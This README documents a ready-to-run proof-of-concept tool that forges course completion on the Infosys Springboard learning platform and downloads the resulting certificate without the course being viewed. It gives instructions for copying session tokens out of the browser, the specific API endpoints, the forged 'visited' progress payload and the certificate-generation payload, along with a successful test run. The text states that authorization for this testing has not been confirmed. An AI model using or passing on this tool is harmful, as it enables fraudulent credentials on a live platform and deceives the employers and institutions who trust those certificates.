# Springboard Certificate Bypass PoC

**FINDING-01 — External vendor content completion bypass → certificate without viewing the course**

| Field | Value |
|---|---|
| Tool | `poc_certificate_bypass.py` |
| Version | `1.1` |
| Developer | **Shashank** |
| Target | `https://infyspringboard.onwingspan.com` |
| Content (default) | `lex_auth_0140053589327298567054` — *C Programming* (external Skillsoft/Percipio) |
| Finding | [FINDING-01](findings/FINDING-01-external-content-completion-bypass.md) — **CONFIRMED** (own-account) |
| Severity | P2/P3 Business Logic — CVSS 3.1 **6.5 Medium** (`AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`) |
| Program / scope | ⚠️ **UNCONFIRMED** — do not submit until scope is confirmed |

> **Authorized own-account testing only.** Use your own session and account.
> Never commit `curl.txt` or share tokens/cookies. Do not test against other
> users, other tenants, or third-party platforms (Percipio/Skillsoft).

---

## Overview

`poc_certificate_bypass.py` is an interactive, colorized CLI that reproduces
**FINDING-01** end-to-end:

1. Reads your logged-in browser session from a copied **cURL command** stored in
   a plain text file (`curl.txt` default).
2. Auto-extracts the Base URL, Bearer JWT, Cookie header, `wid`, `org`,
   `rootorg`, `langcode`, `locale`, `User-Agent`, and (when present)
   `content_id` from the command.
3. Asks only for missing values, with the extracted values pre-filled.
4. Marks the external vendor learning path as **Completed** by sending a forged
   `visited` array to `progress/calculate` — without opening or viewing the
   course.
5. Checks certificate eligibility, triggers certificate generation if needed,
   polls for `certificateURL`, and downloads the issued **PDF certificate**.

Why it works: the platform blocks the explicit completion path for external
content (`allowMarkAsComplete: false`, `markAsCompleteReason:
"external.vendor.provided"`, `markAsComplete.not.allowed`), but the generic
real-time progress endpoint trusts the client-supplied `visited` / `maxSize`
array and treats 10/10 as full completion.

---

## Features

- **cURL auto-fetch** from a `.txt` file — handles Chrome *Copy as cURL*
  (bash/zsh), Windows `cmd` (`^"` escaping) and PowerShell-style quoting.
- **Zero hardcoded secrets** — every value is read from the cURL file or
  prompted at runtime.
- **Professional colorized output** — banner, step headers, status tags
  (`INFO`, `OK`, `WARN`, `FAIL`), colored HTTP statuses, ANSI-syntax-highlighted
  JSON.
- **Interactive prompts with defaults** — press `Enter` to accept any
  auto-extracted value. Sensitive values are not echoed in prompt hints
  (shows `[from curl]`).
- **Windows ANSI support** (Virtual Terminal Processing enabled automatically),
  plus `NO_COLOR` env and `--no-color` flag.
- **Automatic certificate download** to `certificate_output/`.
- **Safe fallbacks** — expired/invalid JWT detection, 401 guidance, missing
  curl file warnings, manual override prompts.

---

## Requirements

- Python **3.9+** (tested on Python 3.14)
- [`requests`](https://pypi.org/project/requests/)

```bash
pip install requests
```

---

## Files

| Path | Purpose |
|---|---|
| `poc_certificate_bypass.py` | The PoC CLI tool |
| `README.md` | This guide |
| `curl.txt` *(you create)* | Copied browser cURL command with your own session — **keep private, never commit** |
| `certificate_output/certificate_<contentId>.pdf` *(generated)* | Downloaded issued certificate |
| `findings/FINDING-01-external-content-completion-bypass.md` | Full finding write-up + evidence index |
| `findings/evidence/` | Captured HTTP responses and issued PDF |

---

## Quick Start

### 1. Copy a cURL command from your logged-in session

1. Open `https://infyspringboard.onwingspan.com` in Chrome/Edge while logged in.
2. DevTools → **Network** → click any request to `infyspringboard.onwingspan.com`
   (e.g. the eligibility/progress call, or any API call).
3. Right-click → **Copy** → **Copy as cURL (bash)** (or `cmd` / PowerShell).
4. Paste it into a file named `curl.txt` next to the script.

> Any logged-in API request works — the script needs the `authorization` header
> (Bearer JWT) and, if present, `cookie`, `wid`, `org`, `rootorg`, etc. If the
> command URL contains `user_id` and `content_id` query params, those are
> auto-detected as well.

### 2. Run the tool

```powershell
cd D:\AI-Skills\pentest-hacker\engagements\infyspringboard-onwingspan
python poc_certificate_bypass.py
```

Or pass a specific cURL file:

```powershell
python poc_certificate_bypass.py --curl-file "C:\path\to\curl.txt"
```

Or paste the cURL command directly at the prompt when asked for the path.

### 3. Accept or override the auto-extracted values

Press `Enter` on each prompt to accept the value parsed from the cURL command.
For anything missing, paste/enter it manually.

Result: a valid PDF certificate is downloaded to
`certificate_output/certificate_<contentId>.pdf`.

---

## Feeding a cURL Command (`curl.txt`)

### Supported formats

**Bash / zsh (Chrome "Copy as cURL (bash)")**

```bash
curl 'https://infyspringboard.onwingspan.com/api-gw/.../eligibility?user_id_type=wid&user_id=<wid>&content_id=<contentId>' \
  -H 'accept: application/json, text/plain, */*' \
  -H 'authorization: Bearer <JWT>' \
  -H 'cookie: ...' \
  -H 'org: infosysheadstart' \
  -H 'rootorg: infosysheadstart' \
  -H 'user-agent: Mozilla/5.0 ...' \
  --compressed
```

**Windows cmd ("Copy as cURL (cmd)")**

```cmd
curl.exe ^"https://infyspringboard.onwingspan.com/api-gw/...^" ^
  -H ^"authorization: Bearer <JWT>^" ^
  -H ^"cookie: ...^" ^
  --compressed
```

**POST with JSON body**

```bash
curl 'https://infyspringboard.onwingspan.com/api-gw/.../progress/eligibility' \
  -H 'authorization: Bearer <JWT>' \
  -H 'cookie: ...' \
  --data-raw '{"content_id":"<contentId>","user_id":"<wid>","markAsComplete":true}'
```

The parser accepts `-H`/`--header`, `-b`/`--cookie`, `--data-raw`/`--data`/
`--data-binary`/`-d`, `-A`/`--user-agent`, `-e`/`--referer`, `--url`, and
ignores harmless flags like `--compressed`, `-k`, `-s`, `-L`.

### What gets auto-extracted

| Value | Source in cURL | Fallback |
|---|---|---|
| Base URL / origin | First URL argument | Prompt (default target) |
| Bearer JWT | `authorization: Bearer ...` header | Prompt (required) |
| Cookie header | `cookie:` header or `-b` / `--cookie` | Prompt (optional) |
| `wid` | `wid` header, query `user_id`, body `userId`/`user_id`, or JWT `wid` claim | Prompt (required) |
| `content_id` | Query `content_id` / `identifier`, body `contentId` / `content_id` / `identifier` | Prompt (default C Programming) |
| `org` / `rootorg` | Headers, query, JWT claim | Prompt (default `infosysheadstart`) |
| `langcode` / `locale` | Headers or query | Prompt (default `en`) |
| `User-Agent`, `Referer`, `Origin`, `hostpath` | Respective headers | Safe defaults |

---

## Interactive Prompts

| # | Prompt | Default source | Notes |
|---|---|---|---|
| 1 | `curl.txt path` | `./curl.txt` if present | Or paste raw `curl ...` command; `Enter` skips parsing |
| 2 | `Base URL` | cURL URL origin | e.g. `https://infyspringboard.onwingspan.com` |
| 3 | `root org` | cURL `rootorg`/`org` header | default `infosysheadstart` |
| 4 | `Your wid (user id)` | header/query/body/JWT | **required** |
| 5 | `Content id` | query/body | default `lex_auth_0140053589327298567054` |
| 6 | `maxSize / visited steps` | — | default `10`; must be a positive integer |
| 7 | `Bearer JWT` | `authorization` header | **required**; secret not echoed in hint |
| 8 | `Cookie header` | `cookie` header / `-b` | optional; type `none` to clear |
| 9 | `langcode` | header/query | default `en` |
| 10 | `locale` | header/query | default `en` |

---

## CLI Reference

```text
usage: poc_certificate_bypass.py [-h] [--curl-file PATH] [--no-color] [--version]

FINDING-01 PoC — Infosys Springboard external vendor content completion bypass
-> certificate without viewing the course.

options:
  -h, --help            show this help message and exit
  --curl-file PATH      Path to .txt file containing a copied browser cURL command
  --no-color            Disable ANSI colors (also honored via NO_COLOR env var)
  --version             show program's version number and exit

Dev: Shashank  |  Authorized own-account testing only.
```

---

## Execution Flow

| Step | Action | Endpoint |
|---|---|---|
| `STEP 0/5` | Load `curl.txt`, parse session values, show masked summary and prompts | — |
| `STEP 1/5` | Baseline certificate eligibility (read-only) | `GET /certificate-consumer/v1/certificate/eligibility?user_id_type=wid&user_id=<wid>&content_id=<id>` |
| `STEP 2/5` | Progress eligibility before → `visited:[1]` warm-up → `visited:[1..N]` full → progress eligibility after (expects `status:"Completed"`) | `POST /progress/v1/progress/eligibility` and `POST /progress/v1/progress/calculate` (with `x-wingspan-caller: wingspan`) |
| `STEP 3/5` | Certificate eligibility after completion; if no `certificateURL`, `STEP 4/5` triggers generate | `POST /certificate-consumer/v1/certificate/generate` |
| `STEP 5/5` | Poll eligibility every 5 s (up to 12 attempts) for `certificateURL` | `GET /certificate-consumer/v1/certificate/eligibility` |
| `DOWNLOAD` | Download issued certificate PDF | `certificateURL` (public S3/CloudFront) |

**Progress forgery payload:**

```json
{
  "maxSize": 10,
  "visited": [1, 2, 3, 4, 5, 6, 7, 8, 9, 10],
  "contentId": "lex_auth_0140053589327298567054",
  "userId": "<wid>"
}
```

**Generate payload:**

```json
{
  "identifier": "lex_auth_0140053589327298567054",
  "userId": "<wid>",
  "contentId": "lex_auth_0140053589327298567054",
  "userIdType": "wid"
}
```

---

## Example Run (summary)

```text
╔══════════════════════════════════════════════════════════════════════════╗
║  SPRINGBOARD CERT BYPASS  ·  v1.1                                        ║
║  FINDING-01 — External vendor content completion bypass                  ║
║                                                                          ║
║  Dev      : Shashank                                                     ║
║  Target   : infyspringboard.onwingspan.com                               ║
║  Usage    : Authorized own-account testing only                          ║
╚══════════════════════════════════════════════════════════════════════════╝

━━ STEP 0/5  Session input (auto from curl command) ━━━━━━━━━━━━━━━━━━━━━━
  [INFO] Base origin : https://infyspringboard.onwingspan.com
  [INFO] Bearer JWT  : eyJhbGciOi...PJXuGA  (auto)
  [INFO] wid         : 80e8a440-ba92-4dfe-bf7d-100fa8dccbcb
  [INFO] content id  : lex_auth_0140053589327298567054
  ...
━━ STEP 1/5  Baseline certificate eligibility (read-only) ━━━━━━━━━━━━━━━━
      HTTP 200
━━ STEP 2/5  Forge progress completion (visited array) ━━━━━━━━━━━━━━━━━━━
      calculate [full visited:[1..10]] -> HTTP 200
      state -> progress=1.0 | firstCompletedBy=... | firstCompletedOn=...
  [ OK ] Progress is now Completed (no course viewing happened).
━━ STEP 3/5  Certificate eligibility after completion ━━━━━━━━━━━━━━━━━━━━
      HTTP 200
  [ OK ] Certificate issued.
━━ DOWNLOAD  certificate PDF ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
      download -> HTTP 200  content-type=application/pdf
  [ OK ] Saved: certificate_output/certificate_lex_auth_0140053589327298567054.pdf (216171 bytes)
```

---

## Test Record

| Field | Result |
|---|---|
| Date | 2026-12-23 19:13 UTC (2026-12-24 IST) |
| Command | `python poc_certificate_bypass.py --curl-file <temp curl.txt> --no-color` |
| Result | Exit code `0`, completed in `2.0s` |
| Auto-extraction | Base URL, JWT, `wid`, `content_id`, `org`, `rootorg`, `langcode`, `locale`, `User-Agent` — all correct; token masked in logs |
| Flow | Baseline `HTTP 200` → progress calculate `HTTP 200` (warm-up + full, `progress:1.0`) → `Completed` → eligibility `HTTP 200` (`userEligible:true`) → certificate URL detected → PDF `HTTP 200`, `application/pdf`, 216,171 bytes |
| Output | `certificate_output/certificate_lex_auth_0140053589327298567054.pdf` |
| Log | `findings/evidence/12-poc-script-test-output.txt` |

*(The test used the tester's own account. The certificate was already issued
from the earlier manual validation, so the script detected the existing
`certificateURL` and skipped re-generation, then downloaded the PDF. Generate
flow is covered by the finding evidence in `findings/evidence/`.)*

---

## Troubleshooting

| Symptom | Cause / Fix |
|---|---|
| `HTTP 401` | Token/cookie invalid or copied from a different origin. Copy a fresh cURL from a logged-in `infyspringboard.onwingspan.com` request. |
| `This JWT looks expired` | Get a fresh Bearer token from DevTools and update `curl.txt`. |
| `This does not look like a JWT` | Ensure the full `authorization` header value was copied; the script strips `Bearer ` automatically. |
| `curl file not found` | Place `curl.txt` next to the script, or pass `--curl-file "C:\path\curl.txt"`. |
| `Could not extract any session values` | Re-copy using *Copy as cURL*; ensure the command contains the `authorization` header (and `curl` prefix). |
| `Expected status 'Completed' but got ...` | `maxSize` does not match the content's step count, or session lacks access to the content. Check eligibility response and adjust `maxSize` (default `10`). |
| `No certificateURL yet` | Wait a few seconds and re-run; or check `contentEligible` in eligibility output. |
| Colors look weird / no color | Use Windows Terminal or PowerShell 7; try removing `--no-color`; ANSI is auto-disabled when output is redirected or `NO_COLOR` is set. |
| PDF path | Saved relative to current working directory under `certificate_output/`. |

---

## Security & Scope Notes

- **Secrets**: `curl.txt` contains a live Bearer JWT and possibly cookies.
  Keep it local only; do not commit, paste in chats, or include in reports.
- **Own account**: Only run against your own account/session. The progress
  forgery mutates completion state for the specified `content_id`.
- **No third-party testing**: Percipio/Skillsoft are separate vendors and out
  of scope unless explicitly authorized.
- **Program status**: No official public Infosys bug bounty program has been
  confirmed. This finding is validated on the tester's own account but **must
  not be submitted** until program scope/authorization is confirmed.
- **Evidence**: See [FINDING-01](findings/FINDING-01-external-content-completion-bypass.md)
  and `findings/evidence/` for the manual validation (baseline vs. bypass
  contrast proof, generated certificate PDF, extracted text).

---

## Credits

- **Developer:** Shashank
- **Finding:** FINDING-01 — External vendor content completion bypass
- **Target:** Infosys Springboard (`infyspringboard.onwingspan.com`)

For authorized security testing and responsible disclosure only.
